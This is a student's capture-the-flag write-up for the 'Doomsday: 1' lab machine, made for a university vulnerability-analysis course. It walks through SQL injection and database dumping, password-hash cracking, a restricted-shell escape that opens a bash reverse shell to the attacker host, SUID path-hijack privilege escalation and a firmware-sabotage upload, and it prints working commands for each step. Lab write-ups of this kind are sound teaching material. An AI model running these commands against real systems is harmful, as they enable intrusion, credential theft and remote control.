# Week 9 - Lab 8: Doomsday: 1 - Full Writeup

Name: Muhammad Aiman Asnawi Bin Azman (52215226183)
Course: IKB21403 - Vulnerability Analysis, UniKL

---

## Phase 0 - Recon

Full port scan on both machines:

```bash
nmap -sV -p- 192.168.56.105
nmap -sV -p- 192.168.56.107
```

![Nmap scan](screenshots/00-nmap-scan.png)

---

## Phase 1 - SQL Injection

The login page on .105 is vulnerable to SQL injection.

Auth bypass:
```sql
' OR 1=1-- -
```

Once the auth bypass worked, I went further and enumerated the database properly through the same field (UNION-based, since the number of columns from the login query was already known):

```sql
' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users-- -
```

This dumped the whole `users` table, including the admin account's password stored as an MD5 hash. The same injection point also lets you read files off the server with `LOAD_FILE`:

```sql
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
```

![SQLi auth bypass](screenshots/01-sqli-bypass.png)
![SQLi UNION dump](screenshots/01-sqli-dump.png)

---

## Phase 2 - Cracking the hash

First tried hashcat, but it failed twice in a row (missing wordlist path, then not enough GPU/device memory for the mode). Switched to John the Ripper with rockyou.txt instead:

```bash
echo "<md5_hash>" > hash.txt
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show --format=raw-md5 hash.txt
```

Out of the 8 hashes dumped from the `users` table, only one cracked - robert's password, `dexter`. The rest stayed uncracked, but one valid login was enough to move forward.

![Hashcat attempt](screenshots/02-hash-crack-attempt.png)
![John crack success](screenshots/02-hash-crack-success.png)

---

## Phase 3 - POP3 mail

Logged into POP3 using the credentials found earlier (robert : dexter):

```bash
nc 192.168.56.105 110
USER robert
PASS dexter
LIST
RETR 1
```

Reading through the mailbox gave several useful pieces of intel: a physical door code (7589), an email thread between robert and a colleague (ella), and - most importantly - a message with the password for the SthenoDevTool (`E3!fBv$3`) and the password to open SthenoDev.zip (`5Ve4QVgqrtmCbBfwWDh6QyTz3baLf6`). That zip contains the dev tool binary plus Project Atlas, a PDF describing the ICBM system itself.

---

## Phase 4 - Reverse engineering the dev tool

SthenoDevTool uses a challenge-response login. After analysing the binary:

- The approval check can be bypassed using the formula user:pass+1.
- It has a restricted "DEV SHELL" that only allows these commands:
  ```
  cat, codesigner, echo, find, g++, head, ls, tail
  ```

![Dev tool](screenshots/04-devtool.png)

---

## Phase 5 - Reverse shell

find is on the whitelist, but find -exec can run any command - used this to break out of the restricted shell.

On Kali (listener):
```bash
nc -lvnp 5555
```

In the DEV SHELL:
```bash
find . -maxdepth 0 -exec /bin/bash -c "/bin/bash -i >& /dev/tcp/192.168.56.104/5555 0>&1" \;
```

After connecting, fixed the PATH (the shell is minimal):
```bash
export PATH=/usr/bin:/bin:/usr/sbin:/sbin
```

Now I have a shell as user developer on .105.

![Reverse shell](screenshots/05-reverse-shell.png)

---

## Phase 6 - Privilege escalation to root

Found a SUID binary, codesigner, that calls date without an absolute path:

```bash
find / -perm -4000 -type f 2>/dev/null

cd /tmp
echo '#!/bin/bash' > date
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> date
chmod +x date

export PATH=/tmp:$PATH
codesigner        # runs our fake 'date' as root

/tmp/rootbash -p
id                # euid=0(root)
```

Root achieved on .105.

![Root euid=0](screenshots/06-root-euid0.png)

---

## Phase 7 - Firmware sabotage

This is the main objective of the box. The firmware needs to still fly correctly (so it passes the CI test) but report overheating, so it self-destructs before reaching the target.

Get the original firmware source. MC.cpp is hidden inside family.jpg, encrypted for a key belonging to Darrell (already in the local keyring). Decryption was done on Kali, since GPG on .105 is restricted by AppArmor:

```bash
gpg --homedir /tmp/home/stheno/.gnupg --decrypt family.jpg > /tmp/MC.cpp
```

Sabotage the temperature check. The function normally writes "-1" (meaning temperature is OK). Changed it to always write "1" (overheat):

```bash
sed 's/"-1"/"1"/' /tmp/MC.cpp > /tmp/update.cpp
```

The file size drops by exactly 1 byte, confirming only the one value changed. The rest of the firmware is untouched, so it still flies correctly.

Encrypt for the admin key. The admin key is expired, so the system time was faked to let GPG accept it:

```bash
gpg --homedir /tmp/home/stheno/.gnupg --yes \
    --faked-system-time 20210101T000000 \
    --trust-model always \
    -r admin@stheno.org \
    --encrypt -o /tmp/update.cpp.gpg /tmp/update.cpp
```

My first attempt used a short fake firmware file instead of the real one and was rejected (BLACKLISTED LIBRARIES / CODE NOT SIGNED). It only worked once I used the real, full firmware with just the temperature check changed.

![Firmware sabotage](screenshots/07-firmware-sabotage.png)

---

## Phase 8 - Deploy and launch

Upload the firmware via FTP:
```bash
ftp -n 192.168.56.107 << 'EOF'
user softwareftp 3VhBVunQYAS7Z5m8
binary
passive
put /tmp/update.cpp.gpg update.cpp.gpg
ls
bye
EOF
```
![FTP upload](screenshots/08-ftp-upload-updatefw.png)

Deploy it on the ICBM control interface:
```bash
nc 192.168.56.107 20507
```
```
WAIT: UPDATEFW   -> code moved to sandbox for testing
WAIT: CKTESTCD   -> [ ACCEPT ] CODE PASSED TESTING AND IS NOW RUNNING IN ALL ICBMS
```
![CKTESTCD accept](screenshots/08-cktestcd-accept.png)

Trigger the launch (safe now, since the firmware makes the missiles overheat):
```
WAIT: OVERRIDE
WAIT: STOPCONN
```
All 10 ICBMs launched, then overheated and self-destructed mid-flight.

![Override launched](screenshots/08-override-launched.png)

---

## Flag

```bash
wget -qO- http://192.168.56.105/flag.php
```
```
Congrats on finishing Doomsday!
~c0rruptedb1t
```
![Flag](screenshots/09-flag.png)

Bonus: `wget -qO- http://192.168.56.107/` also shows a bonus secret flag.

---

Done for IKB21403 Vulnerability Analysis, UniKL. All testing was done in an isolated VirtualBox lab network.
